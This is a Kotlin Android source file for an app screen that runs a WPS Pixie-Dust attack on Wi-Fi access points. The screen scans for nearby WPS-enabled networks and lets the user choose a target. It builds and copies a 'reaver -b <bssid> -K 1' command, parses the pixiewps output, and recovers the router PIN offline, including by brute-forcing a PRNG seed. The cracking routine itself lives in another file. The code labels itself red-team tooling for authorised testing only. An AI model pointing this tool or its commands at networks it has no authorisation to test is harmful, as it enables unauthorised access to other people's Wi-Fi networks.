package com.valkyrie.companion

import android.Manifest
import android.content.pm.PackageManager
import androidx.activity.compose.rememberLauncherForActivityResult
import androidx.activity.result.contract.ActivityResultContracts
import androidx.compose.foundation.background
import androidx.compose.foundation.border
import androidx.compose.foundation.clickable
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Box
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.Row
import androidx.compose.foundation.layout.Spacer
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.padding
import androidx.compose.foundation.layout.width
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.foundation.verticalScroll
import androidx.compose.material3.OutlinedTextField
import androidx.compose.material3.Text
import androidx.compose.runtime.Composable
import androidx.compose.runtime.DisposableEffect
import androidx.compose.runtime.LaunchedEffect
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.rememberCoroutineScope
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.draw.clip
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.platform.LocalContext
import androidx.compose.ui.text.TextStyle
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import androidx.core.content.ContextCompat
import com.valkyrie.companion.ui.Eyebrow
import com.valkyrie.companion.ui.Valkyrie
import com.valkyrie.companion.ui.ValkyrieCard
import com.valkyrie.companion.ui.ValkyrieMono
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext

private fun hexBytes(s: String, len: Int): ByteArray? {
    val clean = s.replace(Regex("[^0-9a-fA-F]"), "")
    if (clean.length != len * 2) return null
    return clean.chunked(2).map { it.toInt(16).toByte() }.toByteArray()
}

private fun hex(b: ByteArray) = b.joinToString("") { "%02x".format(it) }

/**
 * Red-team WPS pixie-dust ([Pixiewps]). Pick a nearby WPS-enabled network, capture its M1-M3 exchange
 * (BFFB WPS sniff / reaver), then recover the PIN offline when the enrollee used a predictable nonce.
 *
 * The phone scans + picks the target and recovers the PIN, but it can't capture the WPS exchange
 * itself — Android doesn't expose the M1-M3 crypto to apps — so the AuthKey/PKE/PKR/E-Hashes/E-Nonce
 * are pasted from an external capture. Authorised testing only.
 */
@Composable
fun PixiewpsScreen(onClose: () -> Unit) {
    val ctx = LocalContext.current
    val scope = rememberCoroutineScope()
    val scanner = remember { WifiBandScanner(ctx) }
    var granted by remember {
        mutableStateOf(ContextCompat.checkSelfPermission(ctx, Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED)
    }
    val permLauncher = rememberLauncherForActivityResult(ActivityResultContracts.RequestPermission()) { granted = it }
    LaunchedEffect(Unit) { if (!granted) permLauncher.launch(Manifest.permission.ACCESS_FINE_LOCATION) }

    var rows by remember { mutableStateOf<List<WifiAudit.ScanRow>>(emptyList()) }
    DisposableEffect(granted) {
        var stop: (() -> Unit)? = null
        if (granted) stop = scanner.start { rows = scanner.auditRows() }
        onDispose { stop?.invoke() }
    }
    LaunchedEffect(granted) {
        while (granted && isActive) { scanner.requestScan(); delay(12_000); rows = scanner.auditRows() }
    }
    val wpsNets = rows.filter { "WPS" in it.capabilities.uppercase() && it.ssid.isNotBlank() }
        .distinctBy { it.bssid.lowercase() }.sortedByDescending { it.rssi }
    var target by remember { mutableStateOf<WifiAudit.ScanRow?>(null) }

    var authKey by remember { mutableStateOf("") }
    var pke by remember { mutableStateOf("") }
    var pkr by remember { mutableStateOf("") }
    var eHash1 by remember { mutableStateOf("") }
    var eHash2 by remember { mutableStateOf("") }
    var eNonce by remember { mutableStateOf("") }
    var busy by remember { mutableStateOf(false) }
    var result by remember { mutableStateOf<String?>(null) }
    var isWin by remember { mutableStateOf(false) }
    var err by remember { mutableStateOf<String?>(null) }
    var prng by remember { mutableStateOf(Pixiewps.Prng.GLIBC) }
    var seedCenter by remember { mutableStateOf((System.currentTimeMillis() / 1000).toString()) }
    var window by remember { mutableStateOf("120") }
    var reaverOut by remember { mutableStateOf("") }

    fun run() {
        val ak = hexBytes(authKey, 32); val p = hexBytes(pke, 192); val q = hexBytes(pkr, 192)
        val h1 = hexBytes(eHash1, 32); val h2 = hexBytes(eHash2, 32); val n = hexBytes(eNonce, 16)
        if (ak == null) { err = "AuthKey must be 32 bytes (64 hex)"; return }
        if (p == null) { err = "PKE must be 192 bytes (384 hex)"; return }
        if (q == null) { err = "PKR must be 192 bytes (384 hex)"; return }
        if (h1 == null) { err = "E-Hash1 must be 32 bytes (64 hex)"; return }
        if (h2 == null) { err = "E-Hash2 must be 32 bytes (64 hex)"; return }
        if (n == null) { err = "E-Nonce must be 16 bytes (32 hex)"; return }
        err = null; busy = true; result = null
        scope.launch {
            val r = withContext(Dispatchers.Default) { Pixiewps.crack(Pixiewps.Input(ak, p, q, h1, h2, n)) }
            busy = false
            if (r != null) { isWin = true; result = "PIN ${r.pin}   (${r.mode.label}${if (Pixiewps.pinValid(r.pin)) ", checksum OK" else ""})" }
            else { isWin = false; result = "No PIN recovered — this capture isn't a predictable-nonce (E-S=0 / E-Nonce) case." }
        }
    }

    fun loadSample() {
        val ak = ByteArray(32) { 0xDE.toByte() }; val p = ByteArray(192) { 0xAB.toByte() }; val q = ByteArray(192) { 0xCD.toByte() }
        val zero = ByteArray(16)
        val psk1 = Pixiewps.hmacSha256(ak, "1234".toByteArray()).copyOf(16)
        val psk2 = Pixiewps.hmacSha256(ak, "5670".toByteArray()).copyOf(16)
        authKey = hex(ak); pke = hex(p); pkr = hex(q)
        eHash1 = hex(Pixiewps.hmacSha256(ak, zero + psk1 + p + q))
        eHash2 = hex(Pixiewps.hmacSha256(ak, zero + psk2 + p + q))
        eNonce = hex(zero); result = null; err = null
    }

    fun brute() {
        val ak = hexBytes(authKey, 32); val p = hexBytes(pke, 192); val q = hexBytes(pkr, 192)
        val h1 = hexBytes(eHash1, 32); val h2 = hexBytes(eHash2, 32); val n = hexBytes(eNonce, 16)
        if (ak == null || p == null || q == null || h1 == null || h2 == null || n == null) { err = "Fill all six fields with valid hex first."; return }
        val center = seedCenter.toLongOrNull() ?: (System.currentTimeMillis() / 1000)
        val win = window.toIntOrNull()?.coerceIn(0, 200_000) ?: 120
        err = null; busy = true; result = null
        scope.launch {
            val r = withContext(Dispatchers.Default) { Pixiewps.crackSeed(Pixiewps.Input(ak, p, q, h1, h2, n), prng, center - win, center + win) }
            busy = false
            if (r != null) { isWin = true; result = "PIN ${r.pin}   (${r.mode.label} · ${prng.label})" }
            else { isWin = false; result = "No PIN in the seed window — widen it, try the other PRNG, or it isn't a time-seeded case." }
        }
    }

    fun fillFromReaver() {
        val a = Pixiewps.parseArgs(reaverOut)
        if (a == null) { err = "Couldn't find -e/-r/-s/-z/-a/-n. Paste the full pixiewps line reaver/bully prints."; return }
        authKey = a.authKey; pke = a.pke; pkr = a.pkr; eHash1 = a.eHash1; eHash2 = a.eHash2; eNonce = a.eNonce
        err = null; result = null
    }

    fun copyReaver(bssid: String, ch: Int?) {
        val cmd = "reaver -i <mon> -b $bssid -c ${ch ?: "?"} -vvv -K 1"
        val clip = ctx.getSystemService(android.content.Context.CLIPBOARD_SERVICE) as android.content.ClipboardManager
        clip.setPrimaryClip(android.content.ClipData.newPlainText("reaver", cmd))
    }

    Column(
        Modifier.fillMaxSize().verticalScroll(rememberScrollState())
            .padding(start = 16.dp, end = 16.dp, top = 2.dp, bottom = 20.dp),
        verticalArrangement = Arrangement.spacedBy(10.dp),
    ) {
        SecHeader("Pixie-Dust", "WPS PIN RECOVERY", onClose)

        ValkyrieCard {
            Text("Pick a WPS network below, capture its M1-M3 with reaver / bully on Kali / NetHunter (neither the phone nor the BFFB can capture WPS), then paste that output to auto-fill the fields and recover the PIN offline. Authorised testing only.",
                color = Valkyrie.faint, fontSize = 10.5.sp, lineHeight = 14.sp)
        }

        // --- target picker ---
        ValkyrieCard {
            Column(verticalArrangement = Arrangement.spacedBy(4.dp)) {
                Eyebrow("NEARBY WPS NETWORKS")
                if (!granted) {
                    Text("Location permission is needed to scan.", color = Valkyrie.muted, fontSize = 11.sp)
                    Spacer(Modifier.width(4.dp))
                    SecButton("Grant location", accent = true) { permLauncher.launch(Manifest.permission.ACCESS_FINE_LOCATION) }
                } else if (wpsNets.isEmpty()) {
                    Text("Scanning… no WPS-enabled APs in range (WPS off is good news).", color = Valkyrie.faint, fontFamily = ValkyrieMono, fontSize = 10.5.sp)
                } else {
                    wpsNets.forEach { n ->
                        val sel = target?.bssid?.equals(n.bssid, true) == true
                        val ch = BandScan.freqToChannel(n.freqMhz)
                        Row(
                            Modifier.fillMaxWidth().clip(RoundedCornerShape(6.dp))
                                .background(if (sel) Valkyrie.amberDim else Color.Transparent)
                                .clickable { target = n }.padding(vertical = 5.dp, horizontal = 4.dp),
                            verticalAlignment = Alignment.CenterVertically,
                        ) {
                            Text("CH${ch ?: "?"}", color = Valkyrie.amber, fontFamily = ValkyrieMono, fontSize = 10.sp, modifier = Modifier.width(46.dp))
                            Column(Modifier.weight(1f)) {
                                Text(n.ssid, color = if (sel) Valkyrie.amber else Valkyrie.fg, fontSize = 12.5.sp, maxLines = 1)
                                Text(n.bssid, color = Valkyrie.muted, fontFamily = ValkyrieMono, fontSize = 9.5.sp)
                            }
                            Text("${n.rssi}", color = Valkyrie.muted, fontFamily = ValkyrieMono, fontSize = 10.5.sp)
                        }
                    }
                }
            }
        }

        target?.let { t ->
            val ch = BandScan.freqToChannel(t.freqMhz)
            ValkyrieCard(border = Valkyrie.amber.copy(alpha = 0.5f)) {
                Column(verticalArrangement = Arrangement.spacedBy(4.dp)) {
                    Text("Target: ${t.ssid}", color = Valkyrie.amber, fontSize = 13.sp, fontWeight = FontWeight.SemiBold)
                    Text("${t.bssid} · ch ${ch ?: "?"}", color = Valkyrie.muted, fontFamily = ValkyrieMono, fontSize = 10.5.sp)
                    Text("The BFFB can't capture WPS — run this on Kali / NetHunter, then paste its output below:",
                        color = Valkyrie.faint, fontSize = 9.5.sp, lineHeight = 13.sp)
                    Text("reaver -i <mon> -b ${t.bssid} -c ${ch ?: "?"} -vvv -K 1",
                        color = Valkyrie.phos, fontFamily = ValkyrieMono, fontSize = 10.sp)
                    SecButton("Copy reaver cmd") { copyReaver(t.bssid, ch) }
                }
            }
        }

        ValkyrieCard {
            Column(verticalArrangement = Arrangement.spacedBy(8.dp)) {
                Eyebrow("AUTO-FILL FROM REAVER / PIXIEWPS")
                Text("Paste the `pixiewps -e … -r … -s … -z … -a … -n …` line reaver/bully prints — the six fields fill automatically.",
                    color = Valkyrie.faint, fontSize = 10.sp, lineHeight = 13.sp)
                OutlinedTextField(
                    value = reaverOut, onValueChange = { reaverOut = it },
                    placeholder = { Text("pixiewps -e … -r … -s … -z … -a … -n …", fontSize = 10.sp) },
                    modifier = Modifier.fillMaxWidth(),
                    textStyle = TextStyle(fontFamily = ValkyrieMono, fontSize = 10.sp),
                    maxLines = 4,
                )
                SecButton("Parse & fill fields", Modifier.fillMaxWidth(), accent = true) { fillFromReaver() }
            }
        }

        Eyebrow("CAPTURED WPS EXCHANGE")
        HexField("AuthKey (32B)", authKey) { authKey = it }
        HexField("PKE (192B)", pke, tall = true) { pke = it }
        HexField("PKR (192B)", pkr, tall = true) { pkr = it }
        HexField("E-Hash1 (32B)", eHash1) { eHash1 = it }
        HexField("E-Hash2 (32B)", eHash2) { eHash2 = it }
        HexField("E-Nonce (16B)", eNonce) { eNonce = it }

        Row(horizontalArrangement = Arrangement.spacedBy(8.dp)) {
            SecButton(if (busy) "Recovering…" else "⚡ Recover PIN", Modifier.weight(1f), accent = true, enabled = !busy) { run() }
            SecButton("Load sample", Modifier.weight(1f), enabled = !busy) { loadSample() }
        }

        ValkyrieCard {
            Column(verticalArrangement = Arrangement.spacedBy(8.dp)) {
                Eyebrow("PRNG SEED BRUTE · ADVANCED")
                Text("If E-S=0 / E-Nonce fail, the nonces may come from a time-seeded PRNG. Set the seed (Unix time of the exchange / AP boot) and a ± window.",
                    color = Valkyrie.faint, fontSize = 10.sp, lineHeight = 13.sp)
                Row(horizontalArrangement = Arrangement.spacedBy(6.dp)) {
                    Pixiewps.Prng.values().forEach { pr ->
                        val sel = prng == pr
                        Box(
                            Modifier.clip(RoundedCornerShape(8.dp)).background(if (sel) Valkyrie.amberDim else Valkyrie.surface2)
                                .border(1.dp, if (sel) Valkyrie.amber else Valkyrie.line, RoundedCornerShape(8.dp))
                                .clickable { prng = pr }.padding(horizontal = 10.dp, vertical = 6.dp),
                        ) { Text(pr.label, color = if (sel) Valkyrie.amber else Valkyrie.muted, fontFamily = ValkyrieMono, fontSize = 10.sp) }
                    }
                }
                Row(horizontalArrangement = Arrangement.spacedBy(8.dp)) {
                    OutlinedTextField(
                        value = seedCenter, onValueChange = { seedCenter = it.filter(Char::isDigit) },
                        label = { Text("seed (unix time)", fontSize = 9.sp, fontFamily = ValkyrieMono) },
                        modifier = Modifier.weight(1.6f), singleLine = true,
                        textStyle = TextStyle(fontFamily = ValkyrieMono, fontSize = 11.sp),
                    )
                    OutlinedTextField(
                        value = window, onValueChange = { window = it.filter(Char::isDigit) },
                        label = { Text("± window", fontSize = 9.sp, fontFamily = ValkyrieMono) },
                        modifier = Modifier.weight(1f), singleLine = true,
                        textStyle = TextStyle(fontFamily = ValkyrieMono, fontSize = 11.sp),
                    )
                }
                SecButton(if (busy) "Bruting…" else "Brute seed window", Modifier.fillMaxWidth(), enabled = !busy) { brute() }
            }
        }

        err?.let { Text("⚠ $it", color = Valkyrie.warn, fontFamily = ValkyrieMono, fontSize = 11.sp) }
        result?.let {
            ValkyrieCard(border = (if (isWin) Valkyrie.live else Valkyrie.muted).copy(alpha = 0.5f)) {
                Column {
                    Eyebrow(if (isWin) "RECOVERED" else "RESULT", if (isWin) Valkyrie.live else Valkyrie.muted)
                    Spacer(Modifier.width(4.dp))
                    Text(it, color = if (isWin) Valkyrie.live else Valkyrie.fg, fontFamily = ValkyrieMono, fontSize = 14.sp, fontWeight = FontWeight.SemiBold)
                }
            }
        }
    }
}

@Composable
private fun HexField(label: String, value: String, tall: Boolean = false, onChange: (String) -> Unit) {
    OutlinedTextField(
        value = value, onValueChange = onChange,
        label = { Text(label, fontSize = 10.sp, fontFamily = ValkyrieMono) },
        modifier = Modifier.fillMaxWidth(),
        singleLine = !tall,
        maxLines = if (tall) 3 else 1,
        textStyle = TextStyle(fontFamily = ValkyrieMono, fontSize = 11.sp),
    )
}
